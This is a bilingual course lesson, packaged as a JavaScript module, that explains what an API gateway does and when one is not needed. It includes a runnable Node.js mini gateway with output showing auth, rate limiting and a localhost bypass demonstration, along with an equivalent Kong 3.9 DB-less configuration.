/**
 * api-gateway — Section 0 — Why a gateway exists / Mục 0 — Vì sao cần API Gateway
 * Soạn: Gemini Neon (agy gemini-4-neon-high) theo scratchpad agy-a-api-gateway/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200, link bài có thật, chống trùng DA-CO.md)
 * · soát kiến thức Gemini Carbon (agy gemini-4-carbon-high). Ghép bằng ghep.mjs 2026-12-27T17:17. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Section 0 — Why a gateway exists|||Mục 0 — Vì sao cần API Gateway",
  description: "Cổng vào duy nhất của hệ thống: nó giải bài toán gì và khi nào là thừa.",
  lessons: [
    {
      title: "Start here (1/2) — What an API gateway is, in everyday words|||Bắt đầu tại đây (1/2) — API Gateway là gì bằng lời đời thường",
      slug: "api-gateway-0-8-bat-dau-tai-day",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu API Gateway bằng hình ảnh quầy lễ tân toà nhà, phân biệt với reverse proxy/load balancer/service mesh, tự chạy gateway mini bằng Node.js và xem bản Kong 3.9 tương đương.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Start here (1/2) · Big picture</span>
<h2>One front door for the whole backend: what an API gateway really does — and when you should skip it</h2>
<p class="lead">When a backend grows from one single server into several services — say a Node.js room service, a Spring Boot booking service and a notification worker — clients suddenly have to remember multiple addresses, and every service starts copy-pasting the same authentication, rate-limiting and logging code. An <strong>API Gateway</strong> puts one shared reception desk in front of them all. In this first lesson you will build a crisp mental model of what a gateway is, see how it differs from a reverse proxy, a load balancer and a service mesh, run a real mini gateway in Node.js (and inspect the equivalent Kong 3.9 config), see how attackers bypass careless setups, and map out the capstone project you will carry through the entire course.</p>
<p>This lesson and <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">Start here (2/2)</a> form the entrance to the course. This one explains the concept, history, comparisons, live mechanics, security angles and course map; the next lesson walks through real situations where a gateway is worth the cost versus where it is pure over-engineering, plus a study rhythm that sticks.</p>

<h3>What an API gateway is — the office building reception desk</h3>
<p>Skip the textbook diagram for one minute and picture a modern office tower that houses ten separate companies. You arrive at the ground floor to drop off a document for the Accounting company on floor 7. You do not climb a fire escape straight to floor 7, and the Accounting company does not hire its own security guard at the street curb. Instead, <strong>every visitor enters through one lobby reception desk</strong>:</p>
<div class="kv-grid">
  <div class="kv"><span class="k">🏢 Lobby reception desk = API Gateway</span><span class="v">One street address for the entire building. Visitors talk to the desk; they never need to know which floor or room number changed last night.</span></div>
  <div class="kv"><span class="k">🗺️ Floor directory = Route</span><span class="v">Rules that map an incoming request (host, path, HTTP method) to the right internal service.</span></div>
  <div class="kv"><span class="k">🚪 Each company = Upstream Service</span><span class="v">An independent backend (for example a Node.js service or a Spring Boot service) that focuses strictly on business logic.</span></div>
  <div class="kv"><span class="k">🪪 Visitor badge check = Auth (API key / JWT / OAuth2)</span><span class="v">Verified once at the front desk. People without a valid badge are turned away before they ever step into an elevator.</span></div>
  <div class="kv"><span class="k">🔄 Turnstile (N people/min) = Rate limiting</span><span class="v">Caps how fast any single visitor or tenant can enter so one noisy client cannot crush the building.</span></div>
  <div class="kv"><span class="k">📌 Notice board at the desk = Response cache</span><span class="v">Frequently asked public answers are posted right at the lobby so the reception answers in milliseconds without bothering floor 7.</span></div>
  <div class="kv"><span class="k">📒 Visitor logbook = Access log &amp; metrics</span><span class="v">Every entry is stamped with a visitor ID, destination, status and duration in one uniform format.</span></div>
  <div class="kv"><span class="k">👥 Gradual shift handover = Canary release</span><span class="v">Send 5% of visitors to the new floor team first; if anything breaks, route them back to the old team instantly.</span></div>
</div>
<p>And the two classic failure modes fit the exact same picture: if the <strong>reception desk closes with no backup staff</strong>, nobody can reach any company inside (a <em>single point of failure</em>); and if the <strong>back alley door is left unlocked</strong>, an attacker walks straight into floor 7, bypassing the badge check, turnstile and logbook completely (a <em>gateway bypass</em>).</p>
<p>Now the formal definition clicks immediately: an <strong>API Gateway</strong> is a server sitting at the edge of your backend that exposes a single entry point to clients, executes cross-cutting API policies once (routing, authentication, rate limiting, caching, CORS, logging, traffic splitting), and forwards clean requests to the right upstream services. In plain words, <strong>CORS</strong> (<em>Cross-Origin Resource Sharing</em>) is the browser rule that only lets a web page at one address read responses from an API at another address when the server explicitly allows it via response headers (<a href="/courses/api-design/learn?lessonSlug=api-6-4-cors">API Design 6.4</a>).</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Client calls one address</span><span class="lz-d">Web, mobile or partner sends <code>GET /api/bookings/list</code> to one gateway domain instead of tracking internal ports.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Route matching</span><span class="lz-d">Gateway matches path/host/method, strips prefix if configured, and picks the target service.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Authentication</span><span class="lz-d">Checks API key, JWT signature or OAuth2 token once; invalid requests get <code>401</code> right at the door.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Rate limit &amp; cache</span><span class="lz-d">Enforces per-consumer quota (<code>429</code> if exceeded) and returns cached public responses without calling upstream.</span></div>
  <div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Forward to upstream</span><span class="lz-d">Passes request plus verified identity and correlation ID to the Node.js or Spring Boot service.</span></div>
  <div class="lz-step"><span class="lz-k">Step 6</span><span class="lz-t">Log &amp; observe</span><span class="lz-d">Records status code, upstream latency and consumer in centralized logs and Prometheus metrics.</span></div>
</div>

<p><strong>What if you do NOT have a gateway in a multi-service team project?</strong> Imagine your project team splits the project into three services: a Node.js service for lab rooms, a Spring Boot service for bookings, and another worker for notifications. Without a gateway, your React web app and mobile app hardcode three hostnames and ports, every service has to maintain its own CORS headers, JWT verification library and rate limiter (in two different languages!), and changing one internal port breaks every frontend build. Moving those shared rules to one gateway removes the duplication.</p>
<div class="callout warn"><p><strong>Equally important — when you do NOT need an API gateway:</strong> if your whole backend is a single Express or Spring Boot monolith serving one frontend, putting Kong in front of it adds a second network hop, another container to operate, and another place for config bugs — while plain Nginx (or your framework middleware) already does everything you need. <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">Start here (2/2)</a> lays out the exact checklist for deciding when a gateway pays off and when to skip it.</p></div>

<h3>How API gateways were born — and who runs them in the real world</h3>
<p>In the era of single monolithic web apps, a plain reverse proxy in front of one application process was enough. The shift happened during the 2010s as teams broke monoliths into microservices and had to serve not just desktop browsers, but iOS apps, Android apps, smart TVs and third-party API partners — each needing slightly different traffic policies and rate limits:</p>
<ul>
  <li><strong>Edge gateways at streaming scale (Netflix Zuul):</strong> Netflix popularized the edge gateway architecture by placing <strong>Zuul</strong> in front of its internal microservices to handle dynamic routing, monitoring, resiliency and security for hundreds of device types — a pattern later documented widely on <em>microservices.io</em> and in Sam Newman&#39;s book <em>Building Microservices</em>.</li>
  <li><strong>Standardizing traffic throttling (April 2012 — RFC 6585):</strong> The IETF published <strong>RFC 6585</strong>, formally defining HTTP status code <code>429 Too Many Requests</code>, which together with the standard <code>Retry-After</code> header became the universal language gateways use to push back abusive or overloaded clients.</li>
  <li><strong>Cloud-managed and plugin-based gateways:</strong> <strong>AWS API Gateway</strong> made managed, pay-per-request gateways standard for cloud and serverless backends; <strong>Google Cloud Apigee</strong> focused on full enterprise API management (developer portals, monetization, strict governance); <strong>Kong</strong> built an extensible plugin ecosystem on top of OpenResty/Nginx (this course uses the official open-source Docker image <code>kong:3.9</code> under the Apache-2.0 license); and Java teams adopted <strong>Spring Cloud Gateway</strong> inside the Spring ecosystem.</li>
  <li><strong>Dedicated API threat models (2023 — OWASP API Security Top 10):</strong> The OWASP Foundation updated its API Security Top 10 (2023 edition), highlighting broken authentication, unrestricted resource consumption and improper inventory management — problems that a properly configured gateway helps mitigate at the perimeter.</li>
</ul>

<p>You will compare these options in depth in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-4-bang-chon">Lesson 7.4</a>, but here is the quick landscape right from day one:</p>
<table>
  <thead>
    <tr><th>Tool</th><th>Core strength</th><th>Trade-off</th><th>Typical fit</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Kong Gateway OSS (<code>kong:3.9</code>)</strong></td><td>Built on OpenResty/Nginx; rich built-in plugins (auth, rate limit, cache, Prometheus) and DB-less declarative YAML.</td><td>Self-hosted operation; advanced plugins like <code>openid-connect</code>, <code>canary</code>, <code>mtls-auth</code> and <code>rate-limiting-advanced</code> are paid.</td><td>Multi-service backends on VPS, Docker or Kubernetes wanting full control without vendor lock-in.</td></tr>
    <tr><td><strong>Plain Nginx</strong></td><td>Tiny footprint, rock-solid speed, you likely already know its config.</td><td>No native API consumer/key registry or ready-made API plugins — complex API policies require Lua or custom code.</td><td>Single monolith, static + one API backend, simple reverse proxy and load balancing.</td></tr>
    <tr><td><strong>AWS API Gateway</strong></td><td>Fully managed, scales automatically, tight integration with AWS Lambda and IAM.</td><td>Billed per request/call volume; tied closely to AWS; payload and timeout limits to watch.</td><td>Serverless or AWS-native teams that do not want to operate gateway servers.</td></tr>
    <tr><td><strong>Google Cloud Apigee</strong></td><td>Full enterprise API lifecycle: analytics, developer portal, billing/monetization, strict governance.</td><td>Higher cost and heavier operational footprint than a lightweight proxy.</td><td>Large enterprises, banks and telcos exposing APIs to external partners.</td></tr>
    <tr><td><strong>Spring Cloud Gateway</strong></td><td>Written in Java/Spring (two starters: WebFlux and WebMvc per Spring Cloud Gateway 5.1.1 docs); fits Java teams naturally.</td><td>You own JVM tuning and write/wire filters in Java code rather than toggling ready-made plugins.</td><td>Organizations standardized on Spring Boot where engineers prefer Java filters over Nginx/Lua.</td></tr>
  </tbody>
</table>
<p><em>Note on Node.js gateways:</em> older tutorials sometimes recommend <code>express-gateway</code>, but its official GitHub repository README explicitly states that the project is no longer maintained — so we will NOT treat it as a production choice (we revisit building custom Node.js gateways vs off-the-shelf tools in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-3-spring-node">Lesson 7.3</a>).</p>

<div class="note-ct"><p><strong>Real production architecture on cuongthai.com:</strong> cuongthai.com currently runs <code>Cloudflare (DNS + proxy) → nginx → Docker Compose</code> on a single 6 GB RAM VPS (Next.js frontend, Express + TypeScript backend, PostgreSQL via Prisma, Redis). Because the web app has one Express backend, <strong>plain Nginx at the door is the right choice</strong> — adding Kong there would be unnecessary overhead. Even so, cuongthai.com has already felt real front-door realities: on <strong>18/08/2026</strong>, building the backend with the wrong Dockerfile (Alpine/musl while Prisma expected glibc) passed build and push but sent the backend into a crash loop, causing the front-door Nginx to return <strong>502 Bad Gateway for about seven minutes</strong>; and <strong>Cloudflare cuts requests exceeding roughly 100–125 seconds with HTTP 524</strong>, forcing long AI tasks onto streaming or background jobs. Interestingly, for its internal AI features, cuongthai.com <em>does</em> use the gateway pattern: all LLM calls pass through a single gateway that routes by task type and trips a circuit breaker on auth errors to fall back to backup providers.</p></div>

<h3>Gateway vs reverse proxy, load balancer and service mesh</h3>
<p>In interviews, candidates constantly blur four networking components because they all forward HTTP traffic. Put all four on one vertical stack and their jobs separate cleanly (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">Lesson 0.1</a> dissects every boundary in detail):</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Reverse Proxy (edge)</span><span class="lz-v">Sits in front of servers to terminate TLS, hide internal IPs, serve static files and forward HTTP (e.g., plain Nginx, Cloudflare). Knows HTTP, not API business consumers.</span></div>
  <div class="lz-layer"><span class="lz-k">2. Load Balancer (L4 / L7)</span><span class="lz-v">Spreads traffic across <strong>multiple identical copies of the same service</strong> (round-robin, least-connections) and drops unhealthy replicas.</span></div>
  <div class="lz-layer"><span class="lz-k">3. API Gateway (north-south edge)</span><span class="lz-v">A reverse proxy <strong>plus API-layer concerns</strong>: routes across <strong>many different services</strong>, verifies API keys/JWTs, enforces per-consumer quotas, caches responses, handles CORS and versions APIs.</span></div>
  <div class="lz-layer"><span class="lz-k">4. Service Mesh (east-west inside)</span><span class="lz-v">Manages <strong>service-to-service traffic inside the cluster</strong> (mTLS — mutual TLS where both sides present certificates — between internal pods, retries, telemetry via sidecars like Istio or Linkerd) — never meant to replace the public front door.</span></div>
</div>

<table>
  <thead>
    <tr><th>Component</th><th>Main question it answers</th><th>Traffic direction</th><th>Where you study it deeply</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Reverse Proxy</strong></td><td>How do I hide internal servers, terminate HTTPS and forward HTTP safely?</td><td>Client → Server</td><td><a href="/courses/nginx">Nginx course</a></td></tr>
    <tr><td><strong>Load Balancer</strong></td><td>Which healthy replica of <em>this same service</em> should take the next request?</td><td>Proxy → Replicas</td><td><a href="/courses/nginx/learn?lessonSlug=nginx-9-1-khoi-upstream">Nginx 9.1</a> &amp; <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-2-upstream-lb">Lesson 1.2</a></td></tr>
    <tr><td><strong>API Gateway</strong></td><td>Who is calling, are they allowed, are they over quota, and which service owns this route?</td><td>External Client → Many Services (North-South)</td><td><strong>This course</strong></td></tr>
    <tr><td><strong>Service Mesh</strong></td><td>How do Service A and Service B talk securely and reliably inside a large cluster?</td><td>Service → Service (East-West)</td><td>Will be covered in depth in <a href="/courses/software-architecture/learn?lessonSlug=swarch-10-2-gateway-bff">Software Architecture 10.2</a> &amp; <a href="/courses/kubernetes">Kubernetes</a></td></tr>
  </tbody>
</table>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/nginx/learn?lessonSlug=nginx-3-1-proxy-pass">Nginx 3.1 (proxy_pass)</a> and <a href="/courses/nginx/learn?lessonSlug=nginx-9-1-khoi-upstream">Nginx 9.1 (upstream &amp; four balancing algorithms)</a>: how a reverse proxy rewrites paths and splits requests across identical backends using round-robin, weights, least_conn or ip_hash. This course builds directly on top of that foundation: instead of re-teaching Nginx directives, we focus on API-level routing, consumer identity, plugin chains, declarative Kong config and multi-service governance.</p></div>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/api-design/learn?lessonSlug=api-5-3-rate-limit">API Design 5.3</a>, <a href="/courses/authentication/learn?lessonSlug=auth-8-1-oauth-la-gi">Authentication 8.1</a> and <a href="/courses/redis/learn?lessonSlug=rd-3-5-gioi-han-tan-suat">Redis 3.5</a>: token-bucket math, OAuth2/OIDC fundamentals and Redis counters inside an application. Here we move those controls to the <strong>gateway layer</strong> so every service behind the door inherits them consistently.</p></div>
<p>Notice the clear boundaries with sibling courses on the platform: REST contract design lives in <a href="/courses/api-design">API Design</a>, cryptography and JWT/OAuth internals live in <a href="/courses/authentication">Authentication</a>, log parsing and tracing pipelines live in <a href="/courses/log-tu-a-den-z">Logs A–Z</a> and <a href="/courses/observability-monitoring">Observability</a>, while Kubernetes Ingress/Gateway API will be covered in depth in <a href="/courses/kubernetes">Kubernetes</a>, volumetric L3/L4/L7 attack mitigation in <a href="/courses/ddos-protection">DDoS Protection</a>, and distributed circuit breakers in <a href="/courses/distributed-systems">Distributed Systems</a>.</p>

<h3>Run it yourself: a mini Node.js API gateway — and its Kong 3.9 equivalent</h3>
<p>Theory sticks when you watch real HTTP packets hit a gateway and get routed, stamped or rejected. Let us do this in two clear layers: first, a <strong>self-contained mini API gateway written in pure Node.js</strong> (zero external packages, runs locally on Node 22+) that really runs and prints real output; second, the <strong>equivalent Kong OSS 3.9 declarative configuration</strong> for you to run with Docker Compose on your own machine.</p>
<p>In the mini demo below, ports <code>21401</code> and <code>21402</code> simulate two independent backend services (a Node.js lab-rooms service and a Spring Boot booking service), while port <code>21400</code> acts as the single API Gateway sitting in front of both. Save the file as <code>chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</span>
import http from 'node:http';

const PORT_GW = 21400;
const PORT_LABS = 21401;
const PORT_BOOKINGS = 21402;

const API_KEYS = new Map([
  ['key-student-01', { consumer: 'student-01', limit: 3 }],
]);
const hits = { labs: 0, bookings: 0 };
const counters = new Map(); <span class="tok-comment">// consumer -&gt; { count, resetAt }</span>

<span class="tok-comment">// 1. Two backend services (simulating a Node.js service and a Spring Boot service)</span>
const labsService = http.createServer((req, res) =&gt; {
  hits.labs++;
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'labs-node',
    path: req.url,
    consumer: req.headers['x-consumer-id'] ?? 'NONE (bypassed!)',
    requestId: req.headers['x-request-id'] ?? 'NONE',
    rooms: ['Lab-A101', 'Lab-IoT-202'],
  }));
});

const bookingsService = http.createServer((req, res) =&gt; {
  hits.bookings++;
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'bookings-spring',
    path: req.url,
    consumer: req.headers['x-consumer-id'] ?? 'NONE (bypassed!)',
    requestId: req.headers['x-request-id'] ?? 'NONE',
    bookings: [{ id: 'BK-01', room: 'Lab-A101', slot: '09:00-11:00' }],
  }));
});

<span class="tok-comment">// 2. Routing table and Mini API Gateway</span>
const ROUTES = [
  { prefix: '/api/labs', target: &#96;http://127.0.0.1:&#36;{PORT_LABS}&#96;, name: 'labs-service' },
  { prefix: '/api/bookings', target: &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}&#96;, name: 'bookings-service' },
];

let reqSeq = 0;
const gateway = http.createServer(async (req, res) =&gt; {
  const start = Date.now();
  const reqId = &#96;gw-&#36;{String(++reqSeq).padStart(3, '0')}&#96;;
  const urlPath = req.url ?? '/';

  <span class="tok-comment">// Step A: Match route and strip prefix (like Kong strip_path: true)</span>
  const route = ROUTES.find((r) =&gt; urlPath === r.prefix || urlPath.startsWith(r.prefix + '/'));
  if (!route) {
    res.writeHead(404, { 'Content-Type': 'application/json', 'X-Request-Id': reqId });
    res.end(JSON.stringify({ error: 'Route not found at gateway' }));
    console.log(&#96;[GW-LOG] &#36;{reqId} &#36;{req.method} &#36;{urlPath} -&gt; 404 (no route)&#96;);
    return;
  }

  <span class="tok-comment">// Step B: Verify API key once at the front door</span>
  const key = req.headers['x-api-key'];
  const auth = typeof key === 'string' ? API_KEYS.get(key) : null;
  if (!auth) {
    res.writeHead(401, { 'Content-Type': 'application/json', 'X-Request-Id': reqId });
    res.end(JSON.stringify({ error: 'Invalid or missing API key' }));
    console.log(&#96;[GW-LOG] &#36;{reqId} &#36;{req.method} &#36;{urlPath} -&gt; 401 (blocked at door)&#96;);
    return;
  }

  <span class="tok-comment">// Step C: Fixed-window rate limit (3 requests per 60s per consumer)</span>
  const now = Date.now();
  let bucket = counters.get(auth.consumer);
  if (!bucket || now &gt;= bucket.resetAt) {
    bucket = { count: 0, resetAt: now + 60_000 };
    counters.set(auth.consumer, bucket);
  }
  if (bucket.count &gt;= auth.limit) {
    const retryAfter = Math.max(1, Math.ceil((bucket.resetAt - now) / 1000));
    res.writeHead(429, {
      'Content-Type': 'application/json',
      'X-Request-Id': reqId,
      'RateLimit-Limit': String(auth.limit),
      'RateLimit-Remaining': '0',
      'Retry-After': String(retryAfter),
    });
    res.end(JSON.stringify({ error: 'Rate limit exceeded', retryAfterSec: retryAfter }));
    console.log(&#96;[GW-LOG] &#36;{reqId} consumer=&#36;{auth.consumer} &#36;{urlPath} -&gt; 429 (limit=&#36;{auth.limit})&#96;);
    return;
  }
  bucket.count++;
  const remaining = auth.limit - bucket.count;

  <span class="tok-comment">// Step D: Forward to upstream with verified identity and request ID</span>
  const downstreamPath = urlPath.slice(route.prefix.length) || '/';
  const upstream = await fetch(route.target + downstreamPath, {
    headers: { 'x-consumer-id': auth.consumer, 'x-request-id': reqId },
  });
  const body = await upstream.text();
  const elapsed = Date.now() - start;

  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Request-Id': reqId,
    'X-Routed-Service': route.name,
    'RateLimit-Limit': String(auth.limit),
    'RateLimit-Remaining': String(remaining),
  });
  res.end(body);
  console.log(&#96;[GW-LOG] &#36;{reqId} consumer=&#36;{auth.consumer} &#36;{urlPath} -&gt; &#36;{route.name}&#36;{downstreamPath} &#36;{upstream.status} (&#36;{elapsed}ms, rem=&#36;{remaining})&#96;);
});

const listen = (srv, port) =&gt; new Promise((ok) =&gt; srv.listen(port, '127.0.0.1', ok));
const close = (srv) =&gt; new Promise((ok) =&gt; srv.close(ok));
const guard = setTimeout(() =&gt; { console.error('Timeout guard triggered'); process.exit(1); }, 15_000);
guard.unref();

async function call(label, url, headers = {}) {
  const r = await fetch(url, { headers });
  const text = await r.text();
  const rem = r.headers.get('ratelimit-remaining');
  const retry = r.headers.get('retry-after');
  const svc = r.headers.get('x-routed-service');
  const meta = [
    svc ? &#96;service=&#36;{svc}&#96; : null,
    rem !== null ? &#96;rem=&#36;{rem}&#96; : null,
    retry ? &#96;Retry-After=&#36;{retry}s&#96; : null,
  ].filter(Boolean).join(', ');
  console.log(&#96;&#36;{label} =&gt; HTTP &#36;{r.status}&#36;{meta ? &#96; [&#36;{meta}]&#96; : ''}&#96;);
  console.log(&#96;  body: &#36;{text}&#96;);
}

try {
  await Promise.all([
    listen(labsService, PORT_LABS),
    listen(bookingsService, PORT_BOOKINGS),
    listen(gateway, PORT_GW),
  ]);

  console.log('=== 1. Goi qua Gateway khong co API key ===');
  await call('REQ 1', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/labs/rooms&#96;);

  console.log('&#92;n=== 2. Goi qua Gateway co API key (chia duong toi 2 service) ===');
  await call('REQ 2', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/labs/rooms&#96;, { 'x-api-key': 'key-student-01' });
  await call('REQ 3', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/bookings/list&#96;, { 'x-api-key': 'key-student-01' });
  await call('REQ 4', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/labs/rooms&#96;, { 'x-api-key': 'key-student-01' });

  console.log('&#92;n=== 3. Vuot han muc (luot thu 4 trong cua so 60s) ===');
  await call('REQ 5', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/bookings/list&#96;, { 'x-api-key': 'key-student-01' });

  console.log('&#92;n=== 4. Duong khong ton tai o Gateway ===');
  await call('REQ 6', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/payments/charge&#96;, { 'x-api-key': 'key-student-01' });

  console.log('&#92;n=== 5. Goc ke xau: di vong cua sau, goi thang service bo qua Gateway ===');
  await call('BYPASS', &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}/list&#96;);

  console.log(&#96;&#92;n=== Tong so lan cham toi service phia sau ===&#96;);
  console.log(&#96;labs-node hits=&#36;{hits.labs}, bookings-spring hits=&#36;{hits.bookings}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all([close(gateway), close(labsService), close(bookingsService)]);
}</code></pre>

<p>Run it from your terminal:</p>
<pre><code class="language-bash">node chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</code></pre>
<div class="out">=== 1. Goi qua Gateway khong co API key ===
[GW-LOG] gw-001 GET /api/labs/rooms -&gt; 401 (blocked at door)
REQ 1 =&gt; HTTP 401
  body: {"error":"Invalid or missing API key"}

=== 2. Goi qua Gateway co API key (chia duong toi 2 service) ===
[GW-LOG] gw-002 consumer=student-01 /api/labs/rooms -&gt; labs-service/rooms 200 (2ms, rem=2)
REQ 2 =&gt; HTTP 200 [service=labs-service, rem=2]
  body: {"service":"labs-node","path":"/rooms","consumer":"student-01","requestId":"gw-002","rooms":["Lab-A101","Lab-IoT-202"]}
[GW-LOG] gw-003 consumer=student-01 /api/bookings/list -&gt; bookings-service/list 200 (1ms, rem=1)
REQ 3 =&gt; HTTP 200 [service=bookings-service, rem=1]
  body: {"service":"bookings-spring","path":"/list","consumer":"student-01","requestId":"gw-003","bookings":[{"id":"BK-01","room":"Lab-A101","slot":"09:00-11:00"}]}
[GW-LOG] gw-004 consumer=student-01 /api/labs/rooms -&gt; labs-service/rooms 200 (0ms, rem=0)
REQ 4 =&gt; HTTP 200 [service=labs-service, rem=0]
  body: {"service":"labs-node","path":"/rooms","consumer":"student-01","requestId":"gw-004","rooms":["Lab-A101","Lab-IoT-202"]}

=== 3. Vuot han muc (luot thu 4 trong cua so 60s) ===
[GW-LOG] gw-005 consumer=student-01 /api/bookings/list -&gt; 429 (limit=3)
REQ 5 =&gt; HTTP 429 [rem=0, Retry-After=60s]
  body: {"error":"Rate limit exceeded","retryAfterSec":60}

=== 4. Duong khong ton tai o Gateway ===
[GW-LOG] gw-006 GET /api/payments/charge -&gt; 404 (no route)
REQ 6 =&gt; HTTP 404
  body: {"error":"Route not found at gateway"}

=== 5. Goc ke xau: di vong cua sau, goi thang service bo qua Gateway ===
BYPASS =&gt; HTTP 200
  body: {"service":"bookings-spring","path":"/list","consumer":"NONE (bypassed!)","requestId":"NONE","bookings":[{"id":"BK-01","room":"Lab-A101","slot":"09:00-11:00"}]}

=== Tong so lan cham toi service phia sau ===
labs-node hits=2, bookings-spring hits=2</div>
<p><em>(Real single run measured on the authoring machine: macOS arm64, Node v22.23.3 — millisecond timings vary on your machine.)</em> Read the last line carefully: six requests went to the gateway, yet <code>labs-node</code> was hit only twice and <code>bookings-spring</code> was hit once via the gateway plus once via the bypass! Both the unauthorized <code>REQ 1</code> (401) and the over-quota <code>REQ 5</code> (429) were stopped at the front desk without spending a single CPU cycle on your backend services.</p>

<p><strong>Now the exact same setup in Kong OSS <code>kong:3.9</code> (DB-less mode):</strong> in production you do not maintain a hand-rolled Node HTTP proxy for routing, auth and quotas. Kong lets you declare those exact services, routes, consumer keys and plugins in one YAML file (<code>_format_version: "3.0"</code>) and boot it with Docker Compose (you will set this up step by step in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Lesson 0.2</a> and <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">Lesson 1.1</a>). Because <code>01-mini-gateway.mjs</code> closes both mock backends immediately after its self-test, first keep a tiny persistent backend runner alive in another terminal (<code>chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</span>
<span class="tok-comment">// Runs continuously to keep both mock backends alive for Kong Docker Compose.</span>
<span class="tok-comment">// macOS / Windows Docker Desktop: node chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</span>
<span class="tok-comment">// Linux: BIND_HOST=172.17.0.1 (or 0.0.0.0 with firewall blocking external access) node chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</span>
import http from 'node:http';

const HOST = process.env.BIND_HOST ?? '127.0.0.1';
const PORT_LABS = 21401;
const PORT_BOOKINGS = 21402;

function createService(name, payload) {
  return http.createServer((req, res) =&gt; {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      service: name,
      path: req.url,
      consumerUsername: req.headers['x-consumer-username'] ?? 'NONE',
      consumerId: req.headers['x-consumer-id'] ?? 'NONE',
      requestId: req.headers['x-request-id'] ?? 'NONE',
      ...payload,
    }));
  });
}

const labs = createService('labs-node', { rooms: ['Lab-A101', 'Lab-IoT-202'] });
const bookings = createService('bookings-spring', {
  bookings: [{ id: 'BK-01', room: 'Lab-A101', slot: '09:00-11:00' }],
});

labs.listen(PORT_LABS, HOST, () =&gt; console.log(&#96;labs-node listening on http://&#36;{HOST}:&#36;{PORT_LABS}&#96;));
bookings.listen(PORT_BOOKINGS, HOST, () =&gt; console.log(&#96;bookings-spring listening on http://&#36;{HOST}:&#36;{PORT_BOOKINGS}&#96;));

function shutdown() {
  labs.close();
  bookings.close();
  process.exit(0);
}
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># docker-compose.yml — Kong OSS 3.9 in DB-less mode</span>
<span class="tok-comment"># (not run on the authoring machine — requires Docker; equivalent behavior ran in the Node mini gateway above)</span>
services:
  kong:
    image: kong:3.9
    environment:
      KONG_DATABASE: "off"
      KONG_DECLARATIVE_CONFIG: /kong/declarative/kong.yml
      KONG_PROXY_ACCESS_LOG: /dev/stdout
      KONG_PROXY_ERROR_LOG: /dev/stderr
      <span class="tok-comment"># Inside the container Kong must listen on 0.0.0.0 so Docker can forward host traffic;</span>
      <span class="tok-comment"># blocking outside access happens on the host publish line "127.0.0.1:8001:8001" below.</span>
      KONG_ADMIN_LISTEN: "0.0.0.0:8001"
    extra_hosts:
      - "host.docker.internal:host-gateway"
    volumes:
      - ./kong.yml:/kong/declarative/kong.yml:ro
    ports:
      - "8000:8000"
      - "127.0.0.1:8001:8001"</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — declarative config for Kong 3.x (DB-less, all plugins are OSS)</span>
<span class="tok-comment"># (not run on the authoring machine — requires Docker; equivalent behavior ran in the Node mini gateway above)</span>
_format_version: "3.0"

services:
  - name: labs-service
    url: http://host.docker.internal:21401
    routes:
      - name: labs-route
        paths:
          - /api/labs
        strip_path: true

  - name: bookings-service
    url: http://host.docker.internal:21402
    routes:
      - name: bookings-route
        paths:
          - /api/bookings
        strip_path: true

consumers:
  - username: student-01
    keyauth_credentials:
      - key: key-student-01

plugins:
  - name: key-auth
    config:
      key_names:
        - x-api-key
  - name: rate-limiting
    config:
      minute: 3
      policy: local
  - name: correlation-id
    config:
      header_name: X-Request-Id
      echo_downstream: true</code></pre>

